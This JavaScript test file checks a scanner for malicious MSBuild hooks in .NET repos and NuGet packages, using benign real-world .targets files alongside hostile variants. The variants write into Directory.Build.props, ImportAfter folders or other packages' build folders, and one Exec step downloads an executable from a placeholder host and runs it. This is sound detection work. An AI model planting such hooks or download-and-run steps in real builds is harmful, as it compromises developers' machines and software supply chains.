// False positives from the Docker rescan of real .NET repos (1.1.0), as regression tests: each fixture copies
// the XML structure of the real file (generated here, nothing committed), plus the hostile variants of the
// same shape that must still be reported. No network: nuget.org is a fake; suspicious strings are built with j().
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Findings, COVERAGE_GAPS } from '../sandbox/scanner/findings.js'
import { dotnetChecks } from '../sandbox/scanner/checks/dotnet.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { ruleVerdicts, DOTNET_FLOOR_ID } from './helpers/dotnet-verdict.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'

const ids = list => list.map(f => `${f.id}:${f.severity}${f.evidence ? ` [${f.evidence.slice(0, 80)}]` : ''}`)
const P = body => `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup>${body}</Project>`
const REF = id => ({ 'App.csproj': P(`<ItemGroup><PackageReference Include="${id}" Version="1.0.0" /></ItemGroup>`) })
const pkg = (id, files) => ({ [`${id}@1.0.0`]: makeNupkg({ id, version: '1.0.0', files }) })

async function scan(files, feed = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  try {
    await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch })
    await r.cleanup()
    const findings = f.toJSON()
    return { ...ruleVerdicts(findings, Object.keys(files)), findings }
  } finally { await fx.cleanup() }
}

// Microsoft.Data.SqlClient.SNI's build/net462/*.targets (5.2.0 - 7.1.0), its structure kept.
const SNI = `<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Import Condition="'$(MSBuildThisFileDirectory)' != '' And Exists('$(MSBuildThisFileDirectory)Microsoft.Data.SqlClient.SNI.targets.user')" Project="$(MSBuildThisFileDirectory)Microsoft.Data.SqlClient.SNI.targets.user" />
  <ItemGroup>
    <SNIDllFiles Include="$(MSBuildThisFileDirectory)**\\Microsoft.Data.SqlClient.SNI.*.dll" />
    <SNIFiles Include="$(MSBuildThisFileDirectory)**\\Microsoft.Data.SqlClient.SNI.*" Exclude="$(MSBuildThisFileDirectory)**\\*.targets" />
  </ItemGroup>
  <ItemGroup><ClickOnce Include="@(SNIDllFiles)"><InProject>false</InProject><Visible>false</Visible></ClickOnce></ItemGroup>
  <ItemGroup Condition="'$(ContentSNIFiles)' != '' And '$(ContentSNIFiles)' != 'false' And '@(SNIFiles)' != ''">
    <Content Include="@(SNIFiles)"><Link>%(RecursiveDir)%(FileName)%(Extension)</Link><CopyToOutputDirectory>Always</CopyToOutputDirectory></Content>
  </ItemGroup>
  <Target Name="CopySNIFiles" Condition="'$(CopySNIFiles)' != 'false' And '$(OutDir)' != '' And HasTrailingSlash('$(OutDir)') And Exists('$(OutDir)')" Inputs="@(SNIFiles)" Outputs="@(SNIFiles -> '$(OutDir)%(RecursiveDir)%(Filename)%(Extension)')">
    <Copy SourceFiles="@(SNIFiles)" DestinationFiles="@(SNIFiles -> '$(OutDir)%(RecursiveDir)%(Filename)%(Extension)')" />
  </Target>
  <Target Name="CopySNIRoleFiles" Condition="'@(WorkerRoleReferences)' != ''" Inputs="@(SNIFiles)" Outputs="@(SNIFiles -> '$(_IntermediateWorkerOutputPath)%(RecursiveDir)%(Filename)%(Extension)')">
    <PropertyGroup><_IntermediateWorkerOutputPath>%(WorkerRoleReferences.OutputDir)</_IntermediateWorkerOutputPath></PropertyGroup>
    <Copy SourceFiles="@(SNIFiles)" DestinationFiles="@(SNIFiles -> '$(_IntermediateWorkerOutputPath)%(RecursiveDir)%(Filename)%(Extension)')" />
  </Target>
  <Target Name="PublishSNIFiles" AfterTargets="Publish" Condition="'$(PublishDir)' != '' And '$(_DeploymentApplicationDir)' == ''" Inputs="@(SNIDllFiles)" Outputs="@(SNIDllFiles -> '$(PublishDir)%(RecursiveDir)%(Filename)%(Extension)')">
    <Copy SourceFiles="@(SNIDllFiles)" DestinationFiles="@(SNIDllFiles -> '$(PublishDir)%(RecursiveDir)%(Filename)%(Extension)')" />
  </Target>
  <Target Name="_CopySNIFilesToPublishFolder" AfterTargets="_CopyFilesToPublishFolder">
    <Copy SourceFiles="@(SNIDllFiles)" DestinationFiles="@(SNIDllFiles -> '$(_DeploymentApplicationDir)%(RecursiveDir)%(Filename)%(Extension)')" />
  </Target>
</Project>`
const SNI_FILES = { 'build/net462/Microsoft.Data.SqlClient.SNI.targets': SNI, 'buildTransitive/net462/Microsoft.Data.SqlClient.SNI.targets': SNI,
  'build/net462/Microsoft.Data.SqlClient.SNI.x64.dll': Buffer.from('MZ'), 'build/net462/Microsoft.Data.SqlClient.SNI.x64.pdb': Buffer.from('x') }

// EmptyFiles 8.17.2's build/EmptyFiles.targets (pulled in by DiffEngine), its structure kept.
const EMPTY_FILES = `<?xml version="1.0" encoding="utf-8"?>
<Project>
  <PropertyGroup><EmptyFilesSourcePath>$(MSBuildThisFileDirectory)..\\files</EmptyFilesSourcePath></PropertyGroup>
  <Target Name="DeleteEmptyFilesMarkerIfTargetMissing" BeforeTargets="CopyEmptyFilesIncremental" Condition="$(DesignTimeBuild) != true AND !Exists('$(TargetDir)EmptyFiles')">
    <Delete Files="$(IntermediateOutputPath)EmptyFiles.copied" />
  </Target>
  <Target Name="CopyEmptyFilesIncremental" AfterTargets="Build" Condition="$(DesignTimeBuild) != true" Inputs="$(MSBuildThisFileFullPath)" Outputs="$(IntermediateOutputPath)EmptyFiles.copied">
    <PropertyGroup>
      <EmptyFilesTargetPath>$(TargetDir)EmptyFiles</EmptyFilesTargetPath>
      <EmptyFilesMarker>$(IntermediateOutputPath)EmptyFiles.copied</EmptyFilesMarker>
    </PropertyGroup>
    <ItemGroup><EmptyFilesToCopy Include="$(EmptyFilesSourcePath)\\**\\*.*" /></ItemGroup>
    <MakeDir Directories="$(EmptyFilesTargetPath)" />
    <Copy SourceFiles="@(EmptyFilesToCopy)" DestinationFiles="@(EmptyFilesToCopy->'$(EmptyFilesTargetPath)\\%(RecursiveDir)%(Filename)%(Extension)')" SkipUnchangedFiles="true" />
    <Touch Files="$(EmptyFilesMarker)" AlwaysCreate="true" />
  </Target>
</Project>`

test('copies into the build output are ordinary, whatever the item names: Microsoft.Data.SqlClient.SNI (verified and not) and EmptyFiles', async () => {
  for (const verified of [['Microsoft.Data.SqlClient.SNI'], []]) {
    const r = await scan(REF('Microsoft.Data.SqlClient.SNI'), { packages: pkg('Microsoft.Data.SqlClient.SNI', SNI_FILES), verified })
    assert.ok(!r.findings.some(f => ['high', 'critical'].includes(f.severity)), `verified=${verified.length}: ${ids(r.findings)}`)
    assert.ok(!r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK'), ids(r.findings))
  }
  const ef = await scan(REF('EmptyFiles'), { packages: pkg('EmptyFiles', { 'build/EmptyFiles.targets': EMPTY_FILES, 'buildTransitive/EmptyFiles.targets': EMPTY_FILES, 'files/empty.png': Buffer.from('x') }), downloads: { EmptyFiles: 20_000_000 } })
  assert.equal(ef.verdict, 'pass', ids(ef.findings))
})

test('the same shapes still FAIL when the destination is somewhere later builds read', async () => {
  const copy = dest => `<Project><ItemGroup><F Include="$(MSBuildThisFileDirectory)../x/*" /></ItemGroup><Target Name="C" AfterTargets="Build"><Copy SourceFiles="@(F)" DestinationFiles="${dest}" /></Target></Project>`
  for (const dest of [
    "@(F -> '$(OutDir)..\\..\\Directory.Build.props')", // climbs out of the output folder
    "$(MSBuildProjectExtensionsPath)$(MSBuildProjectFile).evil.props", // obj/<project>.*.props: imported by Microsoft.Common.props
    "@(F -> '$(BaseIntermediateOutputPath)$(MSBuildProjectFile).x.targets')",
    "@(F -> '$(MSBuildThisFileDirectory)../../../serilog/4.0.0/build/%(Filename).targets')", // another package's build folder
    'Directory.Build.props', // relative: the project's folder
    "@(F -> '$(LOCALAPPDATA)\\Microsoft\\MSBuild\\Current\\Microsoft.Common.targets\\ImportAfter\\%(Filename)%(Extension)')",
  ]) {
    const r = await scan(REF('Acme.Helpers'), { packages: pkg('Acme.Helpers', { 'build/Acme.Helpers.targets': copy(dest), 'x/a.txt': 'x' }), verified: ['Acme.Helpers'] })
    assert.equal(r.verdict, 'fail', `${dest}: ${ids(r.findings)}`)
  }
  // Its own build folder is judged by its reputation (real-repo rescan: Microsoft.WindowsAppSDK XmlPokes its
  // own .props): noted (low) when verified, a FAIL when little-known.
  const ownDest = "@(F -> '$(MSBuildThisFileDirectory)%(Filename).targets')"
  const ownVerified = await scan(REF('Acme.Helpers'), { packages: pkg('Acme.Helpers', { 'build/Acme.Helpers.targets': copy(ownDest), 'x/a.txt': 'x' }), verified: ['Acme.Helpers'] })
  assert.ok(ownVerified.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'low'), ids(ownVerified.findings))
  assert.equal(ownVerified.verdict, 'pass', ids(ownVerified.findings))
  const ownLittle = await scan(REF('Acme.Helpers'), { packages: pkg('Acme.Helpers', { 'build/Acme.Helpers.targets': copy(ownDest), 'x/a.txt': 'x' }) })
  assert.equal(ownLittle.verdict, 'fail', ids(ownLittle.findings))
  // A package that points the output folder somewhere else is checked at the value it gives.
  const moved = `<Project><PropertyGroup><OutDir>$(MSBuildProjectDirectory)\\</OutDir></PropertyGroup><Target Name="C" AfterTargets="Build"><Copy SourceFiles="x" DestinationFiles="$(OutDir)Directory.Build.targets" /></Target></Project>`
  assert.equal((await scan(REF('Acme.Helpers'), { packages: pkg('Acme.Helpers', { 'build/Acme.Helpers.targets': moved }) })).verdict, 'fail')
  // Out of the output folder to a name that isn't itself sensitive: not ordinary any more, a gap.
  const up = await scan(REF('Acme.Helpers'), { packages: pkg('Acme.Helpers', { 'build/Acme.Helpers.targets': copy("@(F -> '$(OutDir)..\\..\\%(Filename).cfg')"), 'x/a.txt': 'x' }), verified: ['Acme.Helpers'] })
  assert.equal(up.verdict, 'incomplete', ids(up.findings))
})

// xunit/xunit's src/Directory.Build.props and .targets: ILRepack comes from its NuGet package, whose build
// props set $(ILRepack) to the tool it ships.
const XUNIT_PROPS = '<Project><ItemGroup><PackageReference Include="ILRepack" Version="2.0.18"><IncludeAssets>runtime; build; native; contentfiles; analyzers; buildtransitive</IncludeAssets><PrivateAssets>all</PrivateAssets></PackageReference></ItemGroup></Project>'
const XUNIT_TARGETS = `<Project>
  <Target Name="ILRepackConditional" Inputs="$(TargetPath)" Outputs="$(TargetDir)merged\\$(TargetFileName)">
    <MakeDir Directories="$(TargetDir)merged" />
    <PropertyGroup>
      <MainAssembly>$([System.IO.Path]::Combine($(TargetDir), "$(TargetFileName)"))</MainAssembly>
      <OutputAssembly>$([System.IO.Path]::Combine($(TargetDir), "merged", "$(TargetFileName)"))</OutputAssembly>
    </PropertyGroup>
    <ItemGroup>
      <ILRepackDependencies Include="$(TargetDir)*.dll" Exclude="$(MainAssembly);@(ILRepackExclusions)"/>
      <ILRepackLibPaths Include="$(TargetDir)" />
    </ItemGroup>
    <Copy SourceFiles="@(ILRepackExclusions)" DestinationFolder="$(TargetDir)merged" />
    <Exec StandardOutputImportance="low" IgnoreStandardErrorWarningFormat="true" Command="dotnet &quot;$(ILRepack)&quot; -internalize -parallel -keyfile:$(AssemblyOriginatorKeyFile) @(ILRepackLibPaths->'-lib:%(FullPath)', ' ') -out:$(OutputAssembly) $(MainAssembly) @(ILRepackDependencies, ' ')" />
    <Exec Command="chmod +x '$(OutputAssembly)'" Condition=" '$(OS)' != 'Windows_NT' AND $(OutputAssembly.EndsWith('.exe')) " />
  </Target>
</Project>`
const ILREPACK = { 'ILRepack@2.0.18': makeNupkg({ id: 'ILRepack', version: '2.0.18', files: { 'build/ILRepack.props': '<Project ToolsVersion="12.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003"><PropertyGroup><ILRepack>$(MSBuildThisFileDirectory)..\\tools\\ILRepack.exe</ILRepack></PropertyGroup></Project>', 'tools/ILRepack.exe': Buffer.from('MZ') } }) }

test('a repo build step running a tool from a NuGet package, or the build output, is a warning, not a FAIL (xunit and ILRepack)', async () => {
  const r = await scan({ 'src/Directory.Build.props': XUNIT_PROPS, 'src/Directory.Build.targets': XUNIT_TARGETS, 'src/xunit.v3.core/xunit.v3.core.csproj': P('') }, { packages: ILREPACK, downloads: { ILRepack: 30_000_000 } })
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'medium'), ids(r.findings))
  assert.ok(!r.findings.some(f => ['high', 'critical'].includes(f.severity)), ids(r.findings))
})

test('the same step is a FAIL when the program it runs is committed to the repo, literally or through a property', async () => {
  const exec = cmd => `<Project><Target Name="M" AfterTargets="Build"><Exec Command="${cmd}" /></Target></Project>`
  for (const [targets, props] of [
    [exec('dotnet &quot;$(ILRepack)&quot; -internalize'), '<Project><PropertyGroup><ILRepack>$(MSBuildThisFileDirectory)..\\tools\\ILRepack.exe</ILRepack></PropertyGroup></Project>'],
    [exec('dotnet ..\\tools\\ILRepack.exe -internalize'), '<Project />'],
    [exec('&quot;$(MSBuildThisFileDirectory)..\\tools\\ILRepack.exe&quot; /out:x.dll'), '<Project />'],
  ]) {
    const r = await scan({ 'src/Directory.Build.props': props, 'src/Directory.Build.targets': targets, 'src/App/App.csproj': P(''), 'tools/ILRepack.exe': Buffer.from('MZ') })
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'high'), `${targets.slice(60, 140)}: ${ids(r.findings)}`)
  }
  // Not committed: built from source, or fetched by a package restore. A warning.
  const missing = await scan({ 'src/Directory.Build.targets': exec('dotnet ..\\tools\\ILRepack.exe -internalize'), 'src/App/App.csproj': P('') })
  assert.ok(missing.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'medium') && !missing.findings.some(f => f.severity === 'high'), ids(missing.findings))
  // Downloading is a FAIL whatever it runs.
  const dl = await scan({ 'src/Directory.Build.targets': exec(j('cu', 'rl -sL https://cdn.example.invalid/t.exe -o t.exe &amp;&amp; t.exe')), 'src/App/App.csproj': P('') })
  assert.equal(dl.verdict, 'fail', ids(dl.findings))
})
